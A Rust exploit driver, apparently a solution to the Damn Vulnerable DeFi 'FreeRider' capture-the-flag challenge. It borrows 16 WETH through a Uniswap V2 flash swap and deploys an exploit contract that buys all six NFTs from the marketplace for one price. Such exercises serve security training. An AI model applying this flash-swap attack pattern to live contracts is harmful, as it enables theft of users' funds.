//! Damn Vulnerable DeFi — FreeRider.
//!
//! Buy all six tokens for one price and hand them to the recovery manager.

use alloy::primitives::U256;
use ctf::ethereum::damn_vulnerable_defi::free_rider::*;
use ctf::{Actor, to_ether};

alloy::sol!(
    #[sol(rpc)]
    FreeRiderExploit,
    "out/DvdFreeRider.sol/FreeRiderExploit.json"
);

pub struct Exploit;

#[async_trait::async_trait]
impl ctf::Exploit for Exploit {
    type Target = Target;

    async fn attack(
        self,
        target: &Target,
        offender: &Actor,
    ) -> eyre::Result<()> {
        let setup = crate::clanker::roles()?;
        let provider = offender.provider();
        let pair =
            UniswapV2Factory::new(target.uniswap_factory, provider.clone())
                .getPair(target.token, target.weth)
                .call()
                .await?;
        let borrow = to_ether(16);
        let (amount0_out, amount1_out) =
            if target.weth.as_slice() < target.token.as_slice() {
                (borrow, U256::ZERO)
            } else {
                (U256::ZERO, borrow)
            };

        FreeRiderExploit::deploy(setup.provider().clone())
            .await?
            .attack(
                pair,
                target.weth,
                target.address,
                target.recovery,
                amount0_out,
                amount1_out,
            )
            .from(offender.address())
            .send()
            .await?
            .watch()
            .await?;
        Ok(())
    }
}
